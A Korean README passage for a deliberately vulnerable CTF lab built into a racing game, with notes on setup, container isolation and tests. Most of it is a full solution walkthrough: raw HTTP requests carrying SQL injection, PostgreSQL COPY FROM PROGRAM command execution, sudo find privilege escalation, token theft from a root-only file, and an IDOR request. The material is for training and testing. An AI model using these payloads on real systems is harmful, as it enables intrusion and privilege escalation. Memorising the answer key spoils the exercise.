| 실제 이미지에서의 재확인 | 완료. 랩은 `postgres:18-alpine` 기반이고 합격 테스트 33개를 통과합니다 (2026-11-15) |

## 랩 (`lab/`)

4단계 체인이 실제로 도는 서버 3개입니다. 2026-11-12 에 만들었고 합격 테스트 33개를 통과합니다 (2026-11-15 재확인).
게임 서버는 노트북에서 그대로 돌고, 랩만 컨테이너에 있습니다.

### 실행

```
cd lab
py -I reset.py --build      # 처음 한 번. 이미지 빌드까지
py -I reset.py              # 한 판 초기화. 준비 완료를 누를 때 게임 서버가 호출
py -I verify.py             # 합격 테스트 33개. 행사 전에 한 번
py -I reset.py --down       # 행사 끝나고 내리기
```

`reset.py` 는 stdout 에 JSON 한 줄을 냅니다.

```json
{"ok": true, "flag": "TEAM_N1TRO{do_y0u_kn0w_sql_injecti0n_7f3a}", "design_token": "dsn_...", "search_api": "http://127.0.0.1:8099/api/v1/timing/search?q="}
```

flag 의 읽기 쉬운 본문은 고정하고 `reset.py` 가 닫는 중괄호 앞에 4자 난수 꼬리를 매 판 붙입니다.
설계 서버 토큰과 DB 비밀번호도 매 판 새로 돕니다. 직접 제출은 같은 세션에서 1~3단계를 통과한 뒤에만
받고, 3단계 증거는 root 전용 파일에 든 현재 판의 정확한 `DESIGN_TOKEN`으로만 인정합니다.

### 구성

| 서버 | 역할 | 노출 |
|---|---|---|
| `timing` | 라이브 타이밍 검색 API. 1단계 SQL 인젝션이 여기 있습니다 | `127.0.0.1:8099` 만 |
| `db` | PostgreSQL 18. 2단계 셸이 떨어지고 3단계로 root 까지 갑니다 | 없음. 내부망에만 |
| `design` | 사내 설계 서버. flag 를 들고 있습니다 | 없음. `db` 에서만 보임 |

| 파일 | 내용 |
|---|---|
| `lab/compose.yaml` | 서버 3개, 네트워크 2개, 격리 설정 |
| `lab/db/Dockerfile` `entrypoint.sh` `init.sql` | 시드 데이터, 숨은 메모, sudo 설정 실수, root 전용 토큰 파일 |
| `lab/timing/app.py` | 취약한 검색 쿼리. 올바른 코드도 `SAFE_QUERY` 로 나란히 두었습니다 |
| `lab/design/app.py` | 토큰 검사와 설계도 |
| `lab/reset.py` | 판마다 난수 flag·토큰·DB 비밀번호로 재생성 |
| `lab/verify.py` | 합격 테스트 33개 |
| `lab/.env` | `reset.py` 가 매 판 새로 씀. 노트북에만 있고 컨테이너에선 안 보입니다 |

### 판마다 초기화

`reset.py` 가 `docker compose up -d --force-recreate --renew-anon-volumes --wait` 를 돕니다.
`--renew-anon-volumes` 가 핵심입니다. postgres 이미지가 익명 볼륨을 만들기 때문에 그게 없으면
DB 가 재사용돼 `init.sql` 이 다시 돌지 않고 초기화가 안 됩니다. 실측으로 토큰이
`dsn_jkszbryc2a...` 에서 `dsn_blp0taug2a...` 로 바뀌고 새 랩이 합격 테스트를 다시 통과하는 것을
확인했습니다. flag 꼬리와 토큰, DB 비밀번호가 모두 바뀝니다.

### 격리 (실측값, 2026-11-12)

참가자는 설계대로 `db` 컨테이너에서 root 를 얻습니다. 그래서 그 root 가 밖으로 못 나가는지를
합격 테스트가 매번 확인합니다. 양성 대조(사내 서버 200 응답)가 통과한 상태에서 측정한 결과입니다.

| 대상 | 결과 |
|---|---|
| 사내 설계 서버 (양성 대조) | `200`. 닿아야 하고 닿습니다 |
| 인터넷 `1.1.1.1`, 외부 DNS `8.8.8.8` | 차단 |
| 노트북 호스트 `host.docker.internal:8099` | 차단 |
| 도커 기본 게이트웨이 `172.17.0.1:8099` | 차단 |
| 노트북 LAN IP `192.168.1.50:8099`, 라우터 `192.168.1.1` | 차단 |
| `/var/run/docker.sock` | 마운트 없음 |
| 노트북 폴더 | 마운트 없음 |
| `CapEff` | `00000000000000cb`. CHOWN, DAC_OVERRIDE, FOWNER, SETGID, SETUID 다섯 개뿐 |

`CAP_NET_ADMIN` 과 `CAP_NET_RAW` 가 없으므로 root 라도 라우팅 조작과 로우 소켓 스캔은 못 합니다.
`db` 는 `internal: true` 네트워크에만 있어서 나가는 경로 자체가 없습니다.

`db` 에만 `no-new-privileges` 를 켜지 않았습니다. 켜면 3단계 sudo 가 막혀 체인이 끊깁니다.
대신 `cap_drop: ALL` 로 비우고 꼭 필요한 다섯 개만 돌려주었습니다.

토큰 누출 차단도 확인했습니다. `env` 와 `cat /proc/1/environ` 둘 다에 토큰이 없습니다.
`entrypoint.sh` 가 root 전용 파일을 심은 뒤 환경변수를 지우고 exec 하며, `db` 만 `init: false`
입니다. `init: true` 면 PID 1 이 tini 가 되고 그 환경에 토큰이 남아 3단계를 건너뛸 수 있습니다.

### 4단계의 함정 하나 (힌트에 꼭 넣으세요)

`COPY ... FROM PROGRAM 'cmd'` 의 `cmd` 는 SQL 문자열 리터럴입니다. `curl -H 'Authorization: ...'`
처럼 명령에 작은따옴표를 쓰면 문자열이 중간에 끊겨 SQL 문법 오류가 납니다. SQL 규칙대로
작은따옴표를 **두 개로 겹쳐** 써야 합니다.

```
COPY o FROM PROGRAM 'curl -s -H ''Authorization: Bearer dsn_...'' http://design:8000/api/blueprints/2027'
```

이걸 모르면 출력이 비어서 "막혀 있다"로 오독합니다. 제 합격 테스트가 처음에 바로 이 함정에
걸려 격리 검사 3건이 거짓 양성으로 통과했습니다. 그래서 테스트에 양성 대조를 넣었습니다.

### 게임 연결 (완료, 2026-11-12)

게임과 랩은 이미 붙어 있습니다. `lab_link.py` 가 그 사이를 잇습니다.

| 파일 | 바뀐 것 |
|---|---|
| `lab_link.py` (새 파일) | 랩 호출, 단계 판정, 힌트 시계, 세션별 체인 상태, 의뢰서 문구, 셸 래퍼 |
| `game.py` | 이름을 넣는 순간 배경에서 랩 초기화 시작, `standings()` 가 랩으로 프록시, `chain/shell` 과 `chain/board` 라우트, 세션 상태에 진행판, V5 를 체인 1단계로 이동 |
| `server.py` | `RACE_CAP_SECONDS` 기본값 420 에서 600 으로 |
| `public/game3d.js` `game.css` `index.html` | 브리핑을 의뢰서로, 검색 결과를 칸 수에 맞춰 렌더, DB 에러 표시, <kbd>Esc</kbd> 메뉴에 4단계 진행판과 셸 콘솔 |

참가자가 쓰는 경로는 여전히 하나입니다. 게임 메뉴의 라이브 타이밍 검색창이
`GET /api/v1/standings?driver=<검색어>` 로 가고, 게임 서버가 그대로 랩에 넘깁니다.

| 라우트 | 하는 일 |
|---|---|
| `GET /api/v1/standings?driver=` | 검색어를 랩으로 넘기고 응답에 진행판을 붙여 돌려줌. 1 ~ 4단계 전부 이 경로 |
| `POST /api/v1/chain/shell` | 타이밍 서버 콘솔. 2단계 통과 전에는 409 `shell_locked` |
| `POST /api/v1/chain/flag` | 설계도 제출 `{"flag": "..."}`. 맞으면 4단계 인정과 회수 시각 기록(처음 한 번만), 틀리면 200 `accepted: false` 와 시도 횟수 |
| `GET /api/v1/chain/board` | 진행판 단독 조회 |
| `GET /api/session/state` | 게임 화면이 1.5초마다 폴링. 여기에 진행판, 회수 시각(`flag`), 끝난 뒤 해설이 실림 |
| `GET /api/tower` | 부스 모니터. `boards.flag` (플래그 제출 랭킹), `boards.finish` (완주 랭킹) |

점수는 체인 4단계(1000점)에 보너스 과제 점수를 더하고 힌트 하나당 20점을 뺍니다.
`V5` 는 체인 1단계가 되었고 보너스로 남는 것은 `V1 V2 V3 V4 V6` 다섯 개입니다.

### 만들면서 잡은 것 세 가지

| 증상 | 원인과 수정 |
|---|---|
| 준비 완료가 13.2초 걸림 | 그 자리에서 랩을 다시 만들었습니다. 이름을 넣는 순간 배경 스레드로 시작하게 바꿔 **1.0초**가 됐습니다 |
| 4단계 페이로드가 잘림 | 검색 입력의 `maxlength` 가 160 이었는데 4단계 구문은 180자가 넘습니다. 2000 으로 올렸습니다 |
| 단계 통과·힌트 알림이 조작을 막음 | 알림이 `inset: 0` 으로 화면 전체를 덮어 클릭과 입력을 가로챘습니다. 힌트는 구석 토스트로 분리하고, 통과 배너는 배경만 `pointer-events: none` 으로 바꿨습니다 |

### 해킹 툴킷 제거 (2026-11-12)

처음에는 화면을 둘로 나눠 왼쪽에 게임, 오른쪽에 해킹 툴킷(메모리 스캐너, 패킷 인터셉트, 리피터, 디코더)을
두었습니다. 이건 설계와 어긋났습니다. 이 게임의 전제는 "겉으로도 속으로도 평범한 레이싱 게임이고 취약점은 전부
서버 쪽에 있다"인데, 화면 절반이 치트엔진처럼 생긴 도구면 그 전제가 첫눈에 깨집니다. 게임이 공격 도구를
쥐여 주는 것도 레드팀 흐름이 아닙니다.

그래서 툴킷을 지우고 전부 게임 안으로 옮겼습니다.

| 삭제 | 옮긴 곳 |
|---|---|
| `public/kit.html` `kit.js` `kit.css` | 없음 (삭제) |
| `/kit` 라우트 | 없음 (삭제). 지금은 404 이고 테스트가 그걸 확인합니다 |
| 오른쪽 패널 전체 | `booth.html` 은 게임 하나만 띄웁니다 |
| 미션 탭 (진행판, 힌트, 해설) | <kbd>Esc</kbd> 메뉴 → 의뢰 진행 |
| 셸 탭 | <kbd>Esc</kbd> 메뉴 → 타이밍 서버 콘솔 (2단계 통과 후 생김) |
| 메모리 스캐너, 패킷 인터셉트, 리피터, 디코더 | 없음. 보너스 과제는 참가자의 개발자 도구나 Burp 로 합니다 |
| `net.js` 의 BroadcastChannel 연결점과 `fetch` 가로채기 | 삭제. `net.js` 는 42줄짜리 평범한 요청 함수만 남았습니다 |
| `shared.js` 의 `N1.raw` (원시 HTTP 조립·파싱), `N1.b64` | 삭제 (툴킷 전용이었고 쓰는 곳이 0 이었습니다. 양성 대조로 `N1.fmt` 는 11곳 적중 확인) |

`race3d.js` 의 상태 저장소(`mem`)는 남겼습니다. 이름만 메모리였고 실제로는 물리와 HUD 가 통째로 쓰는
키/값 저장소라서, 50곳 넘는 호출 지점을 건드릴 이유가 없습니다. 안에 있는 `freezes`, `timeScale`, `churn` 은
스캐너용 잔재이고 지금은 아무도 쓰지 않아 항상 기본값입니다. 그래서 랩 무효 판정에서 "메모리 고정·스피드핵"
항목이 더는 발화하지 않고, 남는 무효 사유는 랩타임 변조·엔진 출력 변조·크레딧 복사 세 개입니다.

보너스 과제 5개(`V1 V2 V3 V4 V6`)는 그대로 둡니다. 전부 서버 쪽 결함이라 설계와 어긋나지 않습니다.
툴킷이 있던 자리를 참가자 도구가 대신할 뿐이고, 그게 실제 진단에 더 가깝습니다.

### 버프 리피터용 원시 요청 (운영진·팀 테스트용)

여기 있는 요청은 전부 **소켓으로 그 바이트 그대로 쏴서 검증한 것**입니다 (2026-11-12).
경로 두 개 각각 1단계부터 flag 까지 `chain=4/4` 완주했고, 포트 8082 와 8083 양쪽에서
같은 결과가 나왔습니다. 음성 대조 4건(쿠키 없음, ready 전, 2단계 전 셸, 따옴표 안 겹침)도
전부 의도대로 막혔습니다. 총 23스텝 중 기대 불일치 0.

버프 안에서 직접 눌러 본 것은 아닙니다. 보낸 바이트가 같다는 것까지만 확인했습니다.

#### 0단계. 세션을 만든다

`n1gp` 쿠키는 `HttpOnly` 라서 자바스크립트로는 못 읽습니다. 셋 중 하나로 구하세요.

1. **버프 안에서 직접 만든다** (아래 0-a, 0-b). **브라우저가 아예 필요 없어서 이게 제일 확실합니다**
2. 크롬 개발자도구 → Application → Cookies. `HttpOnly` 여도 이 화면에서는 보입니다
3. 브라우저를 버프 프록시에 물리고 한 판 시작한 뒤 HTTP history 에서 리피터로 보낸다.
   **단, 주소가 `localhost` 면 이 방법은 안 됩니다** (아래 참고)

> **`localhost` 는 버프 프록시에 안 잡힙니다.** 크롬은 루프백 주소를 프록시에서 기본으로
> 제외합니다. 그래서 `http://localhost:8082/` 로 띄운 게임은 버프 Proxy 탭에 아무것도 안
> 뜹니다. 셋 중 하나를 쓰세요.
>
> * 위 1번처럼 **버프 안에서 세션을 만든다** (브라우저를 안 거치므로 이 문제가 없습니다)
> * **LAN 주소로 접속한다.** `n1tro-race-lan` 설정은 `0.0.0.0` 에 묶이므로
>   `http://<이 PC IP>:8083/` 로 들어가면 프록시에 그대로 잡힙니다
>   (실측 2026-11-12: `http://172.30.1.100:8083/` 200, 반면 `http://172.30.1.100:8082/` 는
>   연결 거부. 플레이 서버 8082 는 루프백에만 묶여 있습니다)
> * 크롬을 `--proxy-server=127.0.0.1:8080 --proxy-bypass-list="<-loopback>"` 로 띄운다

**0-a 세션 만들기. 응답의 `Set-Cookie` 가 이후 모든 요청에 쓰입니다**

```
POST /api/session/start HTTP/1.1
Host: localhost:8082
Content-Type: application/json
Content-Length: 21
Connection: close

{"driver": "redteam"}
```

```
HTTP/1.0 200 OK
Set-Cookie: n1gp=acc9811a588fa9fc.OvKHVyoXNsAUixoo8BAO0ugRqgsklTj7; Path=/; HttpOnly; SameSite=Strict
```

> **`n1gp=` 를 두 번 쓰지 마세요.** 아래 요청들의 `Cookie: n1gp=<sid>.<secret>` 에서
> `<sid>.<secret>` 자리에 넣을 것은 `Set-Cookie` 의 **값만**입니다. 위 예시라면
> `acc9811a588fa9fc.OvKHVyoXNsAUixoo8BAO0ugRqgsklTj7` 이고, `; Path=/` 뒤는 버립니다.
>
> | 쓰는 법 | 결과 |
> |---|---|
> | `Cookie: n1gp=acc9811a588fa9fc.OvKH...` | 200 |
> | `Cookie: n1gp=n1gp=acc9811a588fa9fc.OvKH...` | **401 `no_session`** |
>
> `n1gp=` 가 두 번이면 `server.py:252` 의 `morsel.value.partition(".")` 가
> sid 를 `n1gp=acc9811a588fa9fc` 로 읽어 세션을 못 찾습니다. 실측 2026-11-12.

**0-b 시계를 켠다. 이걸 빼면 이후 전부 `409 not_started`**

```
POST /api/session/ready HTTP/1.1
Host: localhost:8082
Content-Type: application/json
Content-Length: 2
Cookie: n1gp=<sid>.<secret>
Connection: close

{}
```

응답에 `token` (보너스 과제용 JWT), `cap_ms` (제한 시간), `chain` (진행판)이 들어 있습니다.
**여기서부터 10분이 갑니다.** 넘기면 세션이 끝나고 모든 요청이 `410 session_over` 가 됩니다.

`driver` 는 1자에서 14자입니다. 벗어나면 `400 bad_driver` 입니다 (`server.py:169`).

#### 경로 A. 셸 라우트를 쓰는 길 (8요청)

1단계와 2단계는 검색창(`/api/v1/standings`)으로, 3단계부터는 게임이 구문을 대신 감싸 주는
`/api/v1/chain/shell` 로 갑니다. 이 두 라우트는 **`Authorization` 헤더가 필요 없습니다**
(`game.py` 의 `api()` 에서 `bearer()` 호출보다 먼저 분기합니다). 보너스 과제만 필요합니다.

**1-a DB 를 드러낸다**

```
GET /api/v1/standings?driver=%27 HTTP/1.1
Host: localhost:8082
Cookie: n1gp=<sid>.<secret>
Connection: close

```

나오는 것: `db_error: unterminated quoted string at or near "' ORDER BY pos"`.
쿼리 모양이 통째로 보입니다. 아직 `chain=0`.

**1-b 숨은 운영 메모를 꺼낸다. 여기서 1단계 통과**

```
GET /api/v1/standings?driver=%27%20OR%201%3D1%20-- HTTP/1.1
Host: localhost:8082
Cookie: n1gp=<sid>.<secret>
Connection: close

```

나오는 것: 12행(보이는 10 + `[레이스 컨트롤 메모]` 2). `chain=1`.

**2 명령 실행. 통과하면 Esc 메뉴에 타이밍 서버 콘솔이 생긴다**

```
GET /api/v1/standings?driver=%27%3B%20COPY%20maint_out%20FROM%20PROGRAM%20%27id%27%3B%20SELECT%20%2A%20FROM%20maint_out%3B%20-- HTTP/1.1
Host: localhost:8082
Cookie: n1gp=<sid>.<secret>
Connection: close

```

디코딩하면 이것입니다.

```
'; COPY maint_out FROM PROGRAM 'id'; SELECT * FROM maint_out; --
```

나오는 것: `columns=['?column?','t','?column?','?column?']`, 한 행에
`uid=70(postgres) gid=70(postgres) groups=70(postgres)`. `chain=2`.

셸 라우트가 실제로 보내는 것은 2단계 구문입니다 (`lab_link.shell_payload`). 참가자가 넣은
`cmd` 는 여기 한 칸에 들어가고, 안에 있는 작은따옴표는 서버가 알아서 두 개로 겹쳐 줍니다.

```
'; COPY maint_out FROM PROGRAM '<cmd>'; SELECT * FROM maint_out; --
```

**3-a 무엇을 할 수 있는지 본다. 이건 아직 통과가 아니다 (`chain` 그대로 2)**

```
POST /api/v1/chain/shell HTTP/1.1
Host: localhost:8082
Content-Type: application/json
Content-Length: 18
Cookie: n1gp=<sid>.<secret>
Connection: close

{"cmd": "sudo -l"}
```

8줄이 나오고 마지막 줄이 `    (ALL) NOPASSWD: /usr/bin/find` 입니다.

**3-b root 가 된다. 여기서 3단계 통과**

```
POST /api/v1/chain/shell HTTP/1.1
Host: localhost:8082
Content-Type: application/json
Content-Length: 41
Cookie: n1gp=<sid>.<secret>
Connection: close

{"cmd": "sudo find . -exec id \\; -quit"}
```

나오는 것: `uid=0(root) gid=0(root) groups=0(root),1(bin),...` 한 줄. `chain=3`.

**4-a, 4-b, 4-c. 본문만 바뀌고 머리는 3-b 와 같습니다**

| 순서 | 본문 | `Content-Length` | 나오는 것 | chain |
|---|---|---|---|---|
| 4-a | `{"cmd": "sudo find /root -type f"}` | 34 | `/root/backup/design.env` | 3 |
| 4-b | `{"cmd": "sudo find /root/backup/design.env -exec cat {} \\;"}` | 61 | `DESIGN_URL=http://design:8000/api/blueprints/2027` 과 `DESIGN_TOKEN=dsn_...` | 3 |
| 4-c | `{"cmd": "curl -s -H 'Authorization: Bearer <토큰>' http://design:8000/api/blueprints/2027"}` | 117 | 설계도 JSON 과 flag. **통과** | 4 |

`DESIGN_TOKEN` 은 랩을 리셋할 때마다 바뀝니다. 4-b 에서 나온 값을 그대로 4-c 에 넣으세요.
4-c 의 `Content-Length: 117` 은 위 예시 토큰 길이(32자) 기준입니다.

#### 경로 B. 검색창만 쓰는 길 (8요청)

셸 라우트를 아예 안 쓰고 1단계부터 4단계까지 전부 `GET /api/v1/standings?driver=` 하나로
끝내는 길입니다. 머리는 1-a 와 같고 `driver=` 값만 바뀝니다. 1-a, 1-b, 2 는 경로 A 와 동일.

3단계부터는 명령을 2단계 구문 안에 넣습니다. **SQL 문자열 안이므로 명령에 작은따옴표가
있으면 두 개로 겹쳐야 합니다** (4-c 가 그 경우입니다).

아래 표는 **읽기용 디코딩본**입니다. 그대로 복사해 요청 줄에 넣으면 공백 때문에
`400 Bad request syntax` 가 납니다. 붙여넣을 때는 이 절 끝의 `+` 형태를 쓰거나,
버프에서 값을 선택하고 `Ctrl+U` 로 인코딩하세요.

| 순서 | `driver=` 의 디코딩된 값 (읽기용) | chain |
|---|---|---|
| 3-a | `'; COPY maint_out FROM PROGRAM 'sudo -l'; SELECT * FROM maint_out; --` | 2 |
| 3-b | `'; COPY maint_out FROM PROGRAM 'sudo find . -exec id \; -quit'; SELECT * FROM maint_out; --` | 3 |
| 4-a | `'; COPY maint_out FROM PROGRAM 'sudo find /root -type f'; SELECT * FROM maint_out; --` | 3 |
| 4-b | `'; COPY maint_out FROM PROGRAM 'sudo find /root/backup/design.env -exec cat {} \;'; SELECT * FROM maint_out; --` | 3 |
| 4-c | `'; COPY maint_out FROM PROGRAM 'curl -s -H ''Authorization: Bearer <토큰>'' http://design:8000/api/blueprints/2027'; SELECT * FROM maint_out; --` | **4** |

같은 임시 테이블 이름 `o` 를 다섯 번 연속 써도 괜찮습니다. `lab/timing/app.py` 가 요청마다
`psycopg.connect(...)` 로 새 연결을 열고 닫기 때문에 임시 테이블이 남지 않습니다.

#### 인코딩: 공백만 꼭 해야 합니다 (실측)

`driver=` 값을 어디까지 퍼센트 인코딩해야 하는지 전부 재 봤습니다 (4-b 페이로드 기준).

| 어떻게 보냈나 | 결과 |
|---|---|
| 전부 인코딩 (`quote(safe="")`) | 200, 토큰 나옴 |
| 공백을 `+` 로 | 200, 토큰 나옴 |
| `'` 를 raw 로 (`%27` 안 씀) | 200, 토큰 나옴 |
| `;` 를 raw 로 (`%3B` 안 씀) | 200, 토큰 나옴 |
| `=` 를 raw 로 (`%3D` 안 씀) | 200, 통과 |
| `\` 를 raw 로 (`%5C` 안 씀) | 200, 토큰 나옴 |
| `{}` 를 raw 로 (`%7B%7D` 안 씀) | 200, 토큰 나옴 |
| **아무것도 인코딩 안 함** | **400 Bad Request** (요청 줄이 공백으로 쪼개짐. 1-a 만 예외로 200) |
| `%` 하나가 깨진 채로 | 200 인데 `db_error` 뜨고 chain 안 올라감 |
| **이중 인코딩** (`%27` 이 `%2527` 로) | **200, 에러 하나 없이 빈 결과. 제일 위험** |

즉 **공백만 `%20` 이나 `+` 로 바꾸면 나머지는 raw 로 둬도 통과합니다.** 세미콜론이 쿼리
구분자로 잘리지 않는 것도 확인했습니다 (Python 3.13 `parse_qs` 는 `;` 를 구분자로 쓰지 않음).

> **이중 인코딩은 소리 없이 실패합니다. 이게 이 절에서 제일 조심할 것입니다.**
>
> 이미 퍼센트 인코딩된 `driver=` 값에 버프의 `Ctrl+U` 나 편집기 우클릭의
> `URL-encode as you type` 이 한 번 더 걸리면 `%27` 이 `%2527` 이 됩니다. 그러면 서버는
> 그 글자들을 **SQL 문자열 안의 평범한 글자로** 취급하므로 문법 오류조차 안 납니다.
>
> | | 정상 | 이중 인코딩 |
> |---|---|---|
> | HTTP | 200 | **200** |
> | `db_error` | null | **null** |
> | `rows` (1-b) | 12 | **0** |
> | `statements` (2단계) | 4 | **1** |
> | `chain.done` | 올라감 | **그대로** |
>
> HTTP 코드도 `db_error` 도 똑같아서 **"검색 결과가 없네" 로 오해하기 딱 좋습니다.**
> 판정은 `chain.done` 과 `rows` 로 하세요. 한 줄로 확진하는 법은 응답의 `query` 필드입니다.
> 거기에 `%27` 이나 `%25` 가 글자 그대로 박혀 있으면 이중 인코딩입니다.
>
> ```
> 정상      ... driver ILIKE '%' OR 1=1 --%' ORDER BY pos
> 이중      ... driver ILIKE '%%27%20OR%201%3D1%20--%' ORDER BY pos
> ```
>
> 그래서 **값에 이미 `%` 가 보이면 `Ctrl+U` 를 누르지 마세요.** 붙여넣기만 하면 됩니다.
> 반대로 아래 `+` 형태나 디코딩 표처럼 **인코딩이 안 된 글자를 칠 때는 `Ctrl+U` 가 맞습니다.**

그래서 손으로 칠 때는 공백만 `+` 로 바꾼 **읽기 좋은 형태**를 써도 됩니다. 아래 다섯 개로
1단계부터 flag 까지 `chain=4/4` 를 실제로 찍었습니다.

```
driver='
driver='+OR+1=1+--
driver=';+COPY+maint_out+FROM+PROGRAM+'id';+SELECT+*+FROM+maint_out;+--
driver=';+COPY+maint_out+FROM+PROGRAM+'sudo+find+.+-exec+id+\;+-quit';+SELECT+*+FROM+maint_out;+--
driver=';+COPY+maint_out+FROM+PROGRAM+'sudo+find+/root/backup/design.env+-exec+cat+{}+\;';+SELECT+*+FROM+maint_out;+--
driver=';+COPY+maint_out+FROM+PROGRAM+'curl+-s+-H+''Authorization:+Bearer+<토큰>''+http://design:8000/api/blueprints/2027';+SELECT+*+FROM+maint_out;+--
```

`+` 는 쿼리 문자열에서 공백으로 디코딩됩니다. 본문(JSON)에서는 이게 안 통하니 `cmd` 값에는
진짜 공백을 그대로 쓰세요.
가장 조심할 것은 마지막 줄입니다. 퍼센트 escape 를 손으로 고치다 깨뜨리면 **200 이 돌아와서
성공처럼 보이는데** `db_error` 만 바뀌고 단계가 안 올라갑니다. 응답의 `chain.done` 을 보세요.

가장 긴 페이로드는 경로 B 의 4-c 로 인코딩해서 297자입니다. 한도는 `MAX_Q = 2000` 이라 여유가 있습니다.

#### 서버 두 개를 같은 랩에 물리지 마세요 (2026-11-12 실제로 당함)

랩(`lab/`)은 **하나뿐이고 모든 게임 서버가 같은 것을 씁니다.** 그런데 `n1tro-race-play`(8082)는
세션이 시작될 때마다 `docker compose up --force-recreate --renew-anon-volumes` 로 랩을
**통째로 갈아엎습니다.** `n1tro-race-lan`(8083, 터널이 가리키는 쪽)만 `LAB_RESET=0` 이라
리셋하지 않습니다.

그래서 **터널로 한 명이 체인을 타는 중에 누가 `localhost:8082` 에서 한 판 시작하면**, 그
순간 랩이 내려갔다 올라오면서 진행 중이던 요청이 `503 lab_unreachable` 을 받고
`DESIGN_TOKEN` 도 새 값으로 바뀝니다. 실제로 2026-11-12 14:14:29 에 이게 일어났고,
14:14:35 요청이 503, 12초 뒤 14:14:47 요청은 정상이었습니다.

| 증상 | 뜻 |
|---|---|
| `503 lab_unreachable` 이 한두 번 나고 곧 정상 | 랩이 재생성되는 중이었음. 10초쯤 뒤 다시 보내면 됨 |
| 4-b 에서 받은 토큰이 4-c 에서 `401` | 그 사이에 랩이 리셋돼 토큰이 바뀜. 4-b 부터 다시 |

**행사 때는 서버를 하나만 띄우세요.** 테스트 중이라면 터널로 플레이하는 동안 8082 를 건드리지
않으면 됩니다. 둘 다 띄워야 하면 `.claude/launch.json` 의 `n1tro-race-play` 에도
`"LAB_RESET": "0"` 을 넣고, 랩 초기화는 `py lab/reset.py` 로 사람이 직접 하세요.

#### 걸려 넘어지는 자리 (전부 실측)

| 증상 | 원인 |
|---|---|
| **응답이 안 오고 멈춘다** | `Content-Length` 가 실제 본문보다 **크다**. 서버가 남은 바이트를 계속 기다립니다. 버프는 자동으로 맞춰 주지만 손으로 쓰거나 `nc` 로 보내면 당합니다 |
| `400 bad_request` | `Content-Length` 가 실제보다 작다 |
| `400` + `Content-Type: application/json 만 받습니다` | `Content-Type` 헤더를 빼먹음 |
| `401 no_session` | `Cookie: n1gp=` 가 없거나 값이 틀림 |
| `409 not_started` | 0-b (`/api/session/ready`) 를 안 눌렀음 |
| `409 shell_locked` | 2단계 전에 `chain/shell` 을 호출함 |
| `410 session_over` | 10분이 지났음. 0-a 부터 다시 |
| `429 too_many_requests` | 2초 안에 40회를 넘김. 실측: 41번째에서 429. 리피터로 손으로 누르면 못 넘깁니다. 인트루더는 넘깁니다 |

JSON 본문 안에서는 백슬래시를 `\\` 로 한 번 더 씁니다. 버프는 `Ctrl+U` 로 URL 인코딩,
**단 이미 인코딩된 값에는 누르지 마세요 (위 이중 인코딩 경고),**
`Ctrl+Shift+U` 로 디코딩입니다.

#### 보너스 과제는 Bearer 토큰이 필요합니다

체인 4단계와 달리 `teams/<n>/radio`, `garage/car`, `shop/order`, `laps`,
`race-control/penalties` 는 `Authorization: Bearer <토큰>` 이 없으면 `401 missing_token`
입니다. 토큰은 0-b 응답의 `token` 값입니다. 예를 들어 V2 (IDOR) 는 이것 하나입니다.

```
GET /api/v1/teams/1/radio HTTP/1.1
Host: localhost:8082
Authorization: Bearer <0-b 응답의 token>
Cookie: n1gp=<sid>.<secret>
Connection: close

```

우리 팀은 7번입니다. 1번으로 바꿔 보내면 챔피언 팀 무전이 그대로 나옵니다.

### 테스트

```
cd lab && py -I verify.py     # 랩 합격 테스트 33개 (랩이 떠 있어야 함)
py -I tests.py                # 게임/API 회귀 테스트
node --test tests_race3d.cjs tests_frontend.cjs  # 주행 및 화면 회귀 테스트
```

`tests.py` 는 세션을 수십 개 만들기 때문에 `LAB_RESET=0` 을 스스로 설정해서, 랩 컨테이너를
다시 만들지 않고 지금 떠 있는 랩을 그대로 씁니다. 그래서 5초 안에 끝납니다. 랩이 꺼져 있으면
체인 테스트 세 개는 건너뜁니다.

## 라이선스와 면책

MIT 라이선스입니다 (`LICENSE`). 외부 라이브러리, 외부 이미지, 외부 폰트를 쓰지 않아서
3D 렌더러까지 전부 이 리포 안의 코드입니다.

이 프로젝트는 비공식 창작물이고 Formula 1 과 아무 관계가 없습니다. "F1" 과 "Formula 1" 은
Formula One Licensing BV 의 상표입니다. 게임에 나오는 팀 10개와 드라이버 이름은 전부 가상이며
실제 팀이나 선수와 무관합니다.

`lab/` 은 **일부러 취약하게 만든 교육용 랩**입니다. 인터넷에 노출된 서버나 업무용 장비에서
돌리지 마세요. 격리는 `lab/compose.yaml` 의 설정에 의존하고, 그 설정을 바꾸면 컨테이너 안의
root 가 노트북으로 나올 수 있습니다.
